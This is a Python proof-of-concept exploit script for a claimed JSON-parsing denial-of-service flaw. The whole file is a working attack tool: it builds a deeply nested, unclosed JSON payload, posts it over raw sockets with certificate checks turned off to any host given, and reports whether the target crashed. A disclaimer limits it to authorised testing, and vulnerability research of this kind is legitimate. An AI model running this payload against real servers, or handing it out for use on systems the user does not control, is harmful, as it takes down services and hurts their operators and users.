#!/usr/bin/env python3
"""
CVE-2026-143945 — Remote DoS Trigger

Sends a malformed, deeply nested JSON body to an endpoint that JSON.parses
request bodies. On a vulnerable build the failed parse corrupts process
memory; if the application then reuses that body, the process crashes.

This achieves DENIAL OF SERVICE only. It does not attempt code execution.

AUTHORISED TESTING ONLY.

Usage:
  python3 remote_poc.py <host> <port> [--path /] [--depth 10000]
                        [--tls] [--timeout 10] [--dry-run]
"""

import argparse
import socket
import ssl
import sys
import time


def build_payload(depth: int) -> bytes:
    """'[1,\\n' repeated depth times, then '1]'. Outer '[' is never closed."""
    return (b"[1,\n" * depth) + b"1]"


def connect(host, port, tls, timeout):
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((host, port), timeout=timeout)
        return ctx.wrap_socket(raw, server_hostname=host)
    return socket.create_connection((host, port), timeout=timeout)


def send(host, port, path, payload, tls, timeout):
    """Return (ok, detail). ok=False means the connection died (likely a crash)."""
    hdrs = {
        "Host": host,
        "Content-Type": "application/json",
        "Content-Length": str(len(payload)),
        "Connection": "close",
        "User-Agent": "cve-2026-143945-poc",
    }

    req = f"POST {path} HTTP/1.1\r\n".encode()
    for k, v in hdrs.items():
        req += f"{k}: {v}\r\n".encode()
    req += b"\r\n" + payload

    try:
        sock = connect(host, port, tls, timeout)
    except OSError as e:
        return False, f"connect failed: {e}"

    try:
        sock.settimeout(timeout)
        sock.sendall(req)
        chunks = []
        try:
            while True:
                b = sock.recv(4096)
                if not b:
                    break
                chunks.append(b)
                if sum(len(c) for c in chunks) > 8192:
                    break
        except socket.timeout:
            return True, "no response within timeout (server may be hung)"
        data = b"".join(chunks)
        if not data:
            return False, "connection closed with no response"
        line = data.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        return True, f"HTTP response: {line!r}"
    except (ConnectionResetError, BrokenPipeError) as e:
        return False, f"connection reset: {e}"
    except socket.timeout:
        return False, "timed out waiting for server"
    finally:
        try:
            sock.close()
        except OSError:
            pass


def main():
    ap = argparse.ArgumentParser(description="CVE-2026-143945 Remote DoS Trigger")
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--path", default="/")
    ap.add_argument("--depth", type=int, default=10000,
                    help="nesting depth (>= ~7200 required; default 10000)")
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    payload = build_payload(args.depth)
    scheme = "https" if args.tls else "http"
    print(f"[*] target  {scheme}://{args.host}:{args.port}{args.path}")
    print(f"[*] payload {len(payload)} bytes, depth {args.depth}")

    if args.dry_run:
        print("[*] dry-run: nothing sent")
        return 0

    t0 = time.time()
    ok, detail = send(args.host, args.port, args.path, payload,
                      args.tls, args.timeout)
    dt = time.time() - t0
    print(f"[*] request completed in {dt:.2f}s")

    if ok:
        print(f"[+] target RESPONDED  ({detail})")
        print("    -> no crash from this request. The endpoint may not reuse the")
        print("       parsed body, may run a patched build, or a proxy may absorb it.")
        return 0

    print(f"[!] target connection FAILED: {detail}")
    print("    -> consistent with a crash (DoS). Verify the process is gone / restarts.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
